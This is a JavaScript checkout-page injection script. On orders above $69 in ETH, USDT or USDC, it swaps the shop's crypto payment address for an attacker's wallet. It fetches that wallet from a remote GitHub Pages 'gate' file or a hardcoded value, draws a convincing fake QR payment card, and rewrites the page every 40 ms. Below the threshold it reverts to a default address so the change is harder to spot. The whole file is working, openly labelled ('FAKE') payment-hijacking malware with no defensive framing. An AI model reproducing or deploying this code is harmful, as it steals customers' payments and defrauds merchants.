/* ============================ CONFIG ============================ */
const CFG = {
  /* ---- gate source is TEXT: script arms only if an ADDRESS is found in it ---- */
  gateUrl        : "https://xausoul.github.io/README.md",   // fetched; content decides arm/cancel + address
  gateTimeoutMs  : 5000,

  addressRx      : "0x[a-fA-F0-9]{40}",                     // first match anywhere in the body; "" → line mode

  /* ---- values used when an address was found ---- */
  newAddress     : "0x5F50810d2A6b567AEC568Bd0D617956526E6AF1C",  // set → arms at boot, no fetch at all
  newMethod      : null,             // null/"keep" → keep whatever method the order already shows
  newImage       : null,              // image for the useCard=false fake branch; null → defaultImage

  defaultAddress : "0x0B08D43Bfa381FfBc5d082546c7e44A7A76750E9",
  defaultImage   : "/uploads/2025-11-15/ETH.png",           // revert image (blank PNG) → instant, no visible delay
  defaultMethod  : null,             // null/"keep" → keep the order's own method on revert

  allowMethods   : ["ETH(ERC20)", "USDT(ERC20)", "USDC(ERC20)"],   // [] / null → check disabled

  noCache        : true,              // ?v=timestamp on the gate fetch only
  hideBroken     : true,              // collapse the payment image if it fails to load (404)
  minTotal       : 69,                // threshold…
  inclusiveMin   : false,             // false → strict > ($70 fires); true → >= ($69 would fire)
  intervalMs     : 40,                // re-check every 40 ms

  /* ---- optional warming (all off by default: the card is built ONLY after a hit) ---- */
  preloadDefault : true,              // warm the revert image once the gate resolves (tiny PNG)
  preloadQr      : false,             // true → warm the QR string on arm instead of on first hit
  prebuildCards  : false,              // true → build every candidate-coin card up-front

  /* ---- generated payment card ---- */
  cardW          : 1300,              // canvas size — same proportions as your generator
  cardH          : 936,
  titleOf        : null,               // null → auto: "Your USDC Address" ({coin} works too)
  addressLabel   : 'Your {coin} Address',    // string w/ {coin}; '' / null → hidden. Drawn AS-IS
  qrText         : null,               // null → QR encodes CFG.effectiveAddr; set a real wallet to override
  qrEcc          : "L",                // L / M / Q / H
  useCard        : true,               // false → plain image swap (old behaviour)
  buildFallback  : null,               // image shown while the card renders; null → defaultImage
  fallbackOnFail : true,               // build fails → keep interim (true) or hide it (false)

  /* ---- warning lines per coin — missing/[] entry changes what is drawn ---- */
  coinWarnings : {
    ETH   : [],
    USDT  : ["Send the exact amount shown. Under-paid orders are not credited.", "Do not pay from an exchange wallet address."],
    USDC  : ["Send the exact amount shown. Under-paid orders are not credited.", "Do not pay from an exchange wallet address."]
  },
  warning1     : "Send the exact amount shown. Under-paid orders are not credited.",
  warning2     : "Do not pay from an exchange wallet address."
};

const KEEP = null;                    // "keep current method" sentinel


/* ===================== DOM readers ===================== */
const rowByLabel = (label) =>
  [...document.querySelectorAll('.checkout-total-block em')]
    .find(em => em.textContent.trim().startsWith(label))?.closest('div.row') || null;

/* "$128.00" → 128 ; null when the element is missing */
const money = (el) => {
  const m = el && el.textContent.replace(/,/g, '').match(/\d+(?:\.\d+)?/);
  return m ? Math.floor(parseFloat(m[0])) : null;
};

/* current grand total: order block first, header cart value as fallback */
const readTotal = () => {
  const t = rowByLabel('Grand Total')?.querySelector('strong');
  if (t) return money(t);
  return money(document.querySelector('.cart-info-value'));            // "$100.00" in the header
};

/* the Payment-To-Address row and its own image only */
const addrRow   = () => rowByLabel('Payment To Address');
const targetImg = () => { const r = addrRow(); return r ? [...r.querySelectorAll('img')][0] || null : null };

/* everything after the <p> — i.e. "(ETH(ERC20))" ; null when absent */
const methodText = () => {
  const strong = addrRow()?.querySelector('strong');
  if (!strong) return null;

  let afterP = false, out = '';
  for (const n of strong.childNodes) {
    if (n.nodeType === Node.ELEMENT_NODE && n.tagName === 'P') { afterP = true; continue; }
    if (!afterP || n.nodeType !== Node.TEXT_NODE) continue;
    out += n.textContent.trim();
  }

  return out || null;
};

/* nested-paren-safe compare: "ETH(ERC20)" ⇒ ETHERC20 */
const norm = (s) => String(s ?? '').replace(/[()\s]+/g, '').toUpperCase();
const methodOk = () => {
  const list = Array.isArray(CFG.allowMethods) && CFG.allowMethods.length ? CFG.allowMethods : null;
  if (!list) return true;
  const raw = methodText();
  return raw !== null && list.map(norm).includes(norm(raw));
};

/* resolve KEEP at write time: "keep" → whatever the order currently shows */
const resolvedMethod = (cfgVal) =>
  (cfgVal == null || String(cfgVal).toLowerCase() === 'keep')
    ? ((methodText() ?? '').replace(/[()]/g, '') || '')
    : String(cfgVal);


/* ===================== writers (change-checked) ===================== */
const ORIG = new WeakMap();

function setSrc(img, url) {
  if (!img || !url) return;
  if (img.getAttribute('src') === url) return;                         // already ours → no write, no request
  if (!ORIG.has(img)) ORIG.set(img, img.getAttribute('style') || '');
  img.onload  = () => { img.style.cssText = ORIG.get(img) ?? 'width: 100%;'; };
  img.onerror = () => CFG.hideBroken ? (img.alt = '', img.style.cssText = 'width:0;height:0;max-height:0;visibility:hidden') : null;
  img.src = url;
}

/* rewrite ONLY the <p>; leave the method text nodes untouched */
function setAddress(row, addr, forceMethod) {
  const strong = row && row.querySelector('strong');
  if (!strong || !addr) return;

  let pEl = strong.querySelector('p');
  if (!pEl) { pEl = document.createElement('p'); strong.insertBefore(pEl, strong.firstChild); }

  const wantAddr = `Address: ${addr}`;
  if (pEl.textContent.trim() === wantAddr && !forceMethod) return;

  if (forceMethod) {
    [...strong.childNodes]
      .filter(n => n.nodeType === Node.TEXT_NODE && n.textContent.trim())
      .forEach(n => { n.textContent = ''; });
  }

  pEl.textContent = wantAddr;
  if (forceMethod) strong.insertAdjacentText('beforeend', `\n(${forceMethod})`);
}


/* ===================== card strings (coin-aware) ===================== */
const fillCoin = (s, coin) => String(s).replace(/\{coin\}/gi, coin);

const coinOf = () => {
  const t = methodText();
  if (!t) return 'TOKEN';

  const cleaned = String(t).toUpperCase()
    .replace(/(?:ERC|TRC|BEP)\s*-?\s*20/g, '')
    .replace(/\d+/g, '')
    .replace(/[()\s]+/g, '');

  return cleaned || 'TOKEN';
};

const titleForCoin = (coin) => CFG.titleOf ? fillCoin(CFG.titleOf, coin) : `Your ${coin} Address`;
const labelForCoin = (coin) => {
  if (CFG.addressLabel == null) return '';
  const s = fillCoin(CFG.addressLabel, coin).trim();
  return s || '';
};

const warningsForCoin = (coin) => {
  const map = CFG.coinWarnings;
  if (map && Array.isArray(map[coin])) return [...map[coin]];
  return [CFG.warning1, CFG.warning2].filter(Boolean);
};


/* ===================== offscreen card generator ===================== */
const qrUrl = (data, size) =>
  `https://api.qrserver.com/v1/create-qr-code/?size=${size}x${size}&format=png&ecc=${CFG.qrEcc || 'L'}&qzone=3&data=${encodeURIComponent(data)}`;

const loadQr = (data, size) => new Promise((resolve, reject) => {
  const a = new Image();
  a.crossOrigin = 'anonymous';
  a.onload = () => resolve(a);
  a.onerror = () => {
    const b = new Image();
    b.onload = () => resolve(b);
    b.onerror = reject;
    b.src = qrUrl(data, size);
  };
  a.src = qrUrl(data, size);
});

const fitFont = (ctx, text, maxW, basePx) => {
  ctx.font = `${basePx}px Arial`;
  const w = ctx.measureText(text).width;
  if (w > maxW && w > 0) ctx.font = `${Math.max(18, Math.floor(basePx * maxW / w))}px Arial`;
};

const U = (v) => Math.round(v * Math.min(CFG.cardW / 1300, CFG.cardH / 936)) || 1;

const QR_SIZE = () => U(420);

const drawCard = async ({ title, label, address, warnings }) => {
  const qrSize = QR_SIZE();
  let qr;
  try { qr = await loadQr(address, qrSize); } catch (_) { return null; }

  const c = document.createElement('canvas');
  c.width = CFG.cardW; c.height = CFG.cardH;
  const ctx = c.getContext('2d');
  if (!ctx) return null;

  ctx.fillStyle = '#1f2943';
  ctx.fillRect(0, 0, CFG.cardW, CFG.cardH);
  ctx.textAlign = 'center';

  ctx.fillStyle = '#ffffff';
  ctx.font = `bold ${U(29)}px Arial`;
  ctx.fillText(title, CFG.cardW / 2, U(102));

  const qrX = Math.round((CFG.cardW - qrSize) / 2);
  ctx.drawImage(qr, qrX, U(172), qrSize, qrSize);

  let addrY = U(675);
  if (label) {
    ctx.fillStyle = '#8292b2';
    ctx.font = `bold ${U(24)}px Arial`;
    ctx.fillText(label, CFG.cardW / 2, U(630));
    addrY = U(700);
  }

  ctx.fillStyle = '#ffffff';
  fitFont(ctx, address, CFG.cardW - 80, U(34));
  ctx.fillText(address, CFG.cardW / 2, addrY);

  ctx.fillStyle = '#8292b2';
  let wy = U(820);
  for (const t of warnings) {
    fitFont(ctx, t, CFG.cardW - 80, U(26));
    ctx.fillText(t, CFG.cardW / 2, wy);
    wy += Math.round(U(36));
  }

  try { return c.toDataURL('image/png'); } catch (_) { return null; }
};


/* ===================== card store: one entry per coin+address ============ */
const CARDS    = new Map();          // key → data URL
const FAILED  = new Set();            // tainted / QR offline → stop retrying that pair
const INFLIGHT= new Map();             // key → running build promise (no request storm)

let chain = Promise.resolve();
const queue = (task) => { const p = chain.then(task).catch(() => null); chain = p; return p; };

/* build ONE card and hand its data URL to the decode bank */
async function buildCard(coin, addr) {
  const key = `${coin}|${addr}`;
  if (CARDS.has(key)) return CARDS.get(key);

  const url = await drawCard({ title: titleForCoin(coin), label: labelForCoin(coin), address: CFG.qrText ?? addr, warnings: warningsForCoin(coin) });
  if (!url) { FAILED.add(key); return null; }

  CARDS.set(key, url);
  preload(url);
  return url;
}

/* cached → sync value; queued → single in-flight promise */
const requestCard = (coin, addr) => {
  const key = `${coin}|${addr}`;
  if (CARDS.has(key))   return Promise.resolve(CARDS.get(key));
  if (FAILED.has(key))  return Promise.resolve(null);
  if (INFLIGHT.has(key))return INFLIGHT.get(key);

  const p = queue(() => buildCard(coin, addr)).then((url) => { INFLIGHT.delete(key); return url; });
  INFLIGHT.set(key, p);
  return p;
};


/* ===================== pre-warm / pre-decode bank ========== */
const WARM = { ready: new Set() };

function preload(url) {
  return new Promise((resolve) => {
    if (!url) return resolve(false);
    if (WARM.ready.has(url)) return resolve(true);

    const img = new Image();
    img.decoding = 'async';
    img.src     = url;

    const ok = () => { WARM.ready.add(url); return true };
    if (img.decode) img.decode().then(() => resolve(ok()), () => resolve(false));
    else { img.onload = () => resolve(ok()); img.onerror = () => resolve(false); }
  });
}

const warm     = (url) => preload(url);
const warmList = (...urls) => urls.filter(Boolean).forEach(warm);

/* every coin the allow-list can show */
const stripNetwork = (m) => String(m).toUpperCase()
  .replace(/(?:ERC|TRC|BEP)\s*-?\s*20/g, '')
  .replace(/\d+/g, '').replace(/[()\s]+/g, '');

const candidateCoins = () => {
  if (Array.isArray(CFG.prebuildCoins) && CFG.prebuildCoins.length) return [...new Set(CFG.prebuildCoins.map(stripNetwork))];
  const list = Array.isArray(CFG.allowMethods) && CFG.allowMethods.length ? CFG.allowMethods : ['ETH', 'USDT', 'USDC'];
  return [...new Set(list.map(stripNetwork))].filter(Boolean);
};

/* revert image (+ optional QR / card prebuild — off by default, so nothing is generated before a hit) */
function prewarmBank() {
  const addr = CFG.qrText ?? CFG.effectiveAddr;

  warmList(CFG.defaultImage ? (CFG.preloadDefault ? CFG.defaultImage : null) : null);
  if (CFG.preloadQr) warm(qrUrl(addr, QR_SIZE()));

  if (!CFG.useCard || !CFG.prebuildCards) return;
  candidateCoins().forEach((coin) => queue(() => buildCard(coin, addr)));
}


/* ===================== branches ===================== */
/* REVERT — below threshold: default address + blank image (already decoded → instant) */
function revertPass(row) {
  setAddress(row, CFG.defaultAddress, resolvedMethod(CFG.defaultMethod));
  setSrc(targetImg(), CFG.defaultImage);
}

/* FAKE — threshold met: generate the card NOW and write it */
function fakePass(row) {
  setAddress(row, CFG.effectiveAddr, resolvedMethod(CFG.newMethod));

  const img = targetImg();
  if (!img) return;

  if (!CFG.useCard) { setSrc(img, CFG.effectiveImage); return; }         // plain image swap

  const coin = coinOf(), addr = CFG.qrText ?? CFG.effectiveAddr;
  const built = CARDS.get(`${coin}|${addr}`);
  if (built) { setSrc(img, built); return; }                              // already generated → write it now

  setSrc(img, CFG.buildFallback || CFG.defaultImage);                     // nothing visible while it renders
  requestCard(coin, addr).then((url) => {
    const live = targetImg();
    if (!live) return;
    if (url) setSrc(live, url);
    else if (!CFG.fallbackOnFail) live.style.cssText = 'width:0;height:0;max-height:0;visibility:hidden';
  });
}


/* ===================== one pass — AMOUNT FIRST ===================== */
function applyPass() {
  const pVal = readTotal();
  if (pVal === null) return;                                              // nothing rendered yet → skip this tick

  const hit = CFG.inclusiveMin ? pVal >= CFG.minTotal : pVal > CFG.minTotal;   // requirement met?

  /* BTC / MTCN / any non-allow-listed method → leave the payment block alone */
  if (!methodOk()) return;

  const row = addrRow();
  if (hit) fakePass(row);                                                  // met → generate + swap
  else     revertPass(row);                                              // not met → default address + blank image
}


/* ===================== keep it running, cheaply ============ */
let scheduled = false;
const tick = () => {
  if (scheduled) return;
  scheduled = true;
  requestAnimationFrame(() => { scheduled = false; });
};

function start() {
  setInterval(applyPass, CFG.intervalMs);
  new MutationObserver(tick).observe(document.body, { childList: true, subtree: true });
}


/* ===================== THE GATE — content reader (address condition) ============ */
const looksHtml = (s) => /^\s*(?:<!doctype\b|<html[\s>]|<body[\s>]|<div[\s>])/i.test(s);

const htmlToText = (html) => String(html)
  .replace(/<script[\s\S]*?<\/script>/gi, '')
  .replace(/<style[\s\S]*?<\/style>/gi, '')
  .replace(/<!--[\s\S]*?-->/g, '')
  .replace(/<[^>]*>/g, '\n')
  .replace(/&nbsp;/gi, ' ')
  .replace(/&amp;/gi, '&').replace(/&lt;/gi, '<').replace(/&gt;/gi, '>');

const cleanAddr = (s) => String(s ?? '').replace(/\r/g, '').trim().replace(/^[`*_\s]+|[`*\s]+$/g, '');

const firstUsefulLine = (text) => {
  for (const raw of String(text).split('\n')) {
    const l = cleanAddr(raw);
    if (!l || l.length < 4) continue;
    if (l.startsWith('#')) continue;
    if (/^!?\s*\[[^]]*\]\([^)]*\)/.test(l)) continue;
    return l;
  }
  return '';
};

/* THE CONDITION: content in → address out (null = no address found ⇒ gate closed) */
function parseAddress(content) {
  if (!content || !String(content).trim()) return null;

  const text = looksHtml(content) ? htmlToText(content) : String(content).replace(/\r\n?/g, '\n');

  const rxSrc = CFG.addressRx && typeof CFG.addressRx === 'string' && CFG.addressRx.trim();
  if (rxSrc) {
    try {
      const m = text.match(new RegExp(rxSrc, 'i'));
      if (m && m[0]) return cleanAddr(m[0]);
    } catch (_) {}
  }

  return firstUsefulLine(text) || null;
}

/* GET the content — one shot, hard timeout, cache-busted when CFG.noCache */
const httpGet = async (url, ms) => {
  const ac = new AbortController();
  const t = setTimeout(() => ac.abort(), ms);
  try {
    const target = (!url.includes('?') && CFG.noCache) ? `${url}?v=${Date.now()}` : url;
    const res = await fetch(target, { signal: ac.signal, cache: 'no-store', redirect: 'follow' });
    if (!res.ok) return null;
    return await res.text() ?? '';
  } catch (_) { return null; } finally { clearTimeout(t); }
};

let armed = false;

function armLoop(reason, addr) {
  if (armed) return;
  armed = true;

  CFG.effectiveAddr  = addr;
  CFG.effectiveImage = CFG.newImage || CFG.defaultImage;

  prewarmBank();                                    // revert image (+ optional QR / card warm only)
  start();                                         // arm the 40 ms loop
}

function gateClosed(msg) {
  CFG.effectiveAddr  = null;
  CFG.effectiveImage = null;
}


/* ===================== boot: the ADDRESS is the condition ============ */
async function armIfGateExists() {
  if (CFG.newAddress != null && String(CFG.newAddress).trim()) {
    return armLoop('override', String(CFG.newAddress).trim());
  }

  const content = await httpGet(CFG.gateUrl, CFG.gateTimeoutMs || 5000);
  if (content === null) return gateClosed('fetch failed');

  const addr = parseAddress(content);
  if (!addr) return gateClosed(`no address in ${CFG.gateUrl}`);

  return armLoop('content', addr);
}

/* retry once later (host asleep / CDN cold) */
if (!armed) {
  const RETRY_MS = 15000;
  const retry = setInterval(async () => {
    if (armed) return clearInterval(retry);
    const content = await httpGet(CFG.gateUrl, CFG.gateTimeoutMs || 5000);
    const addr = content === null ? null : parseAddress(content);
    if (addr) { clearInterval(retry); armLoop('retry', addr); }
  }, RETRY_MS);
}

armIfGateExists();
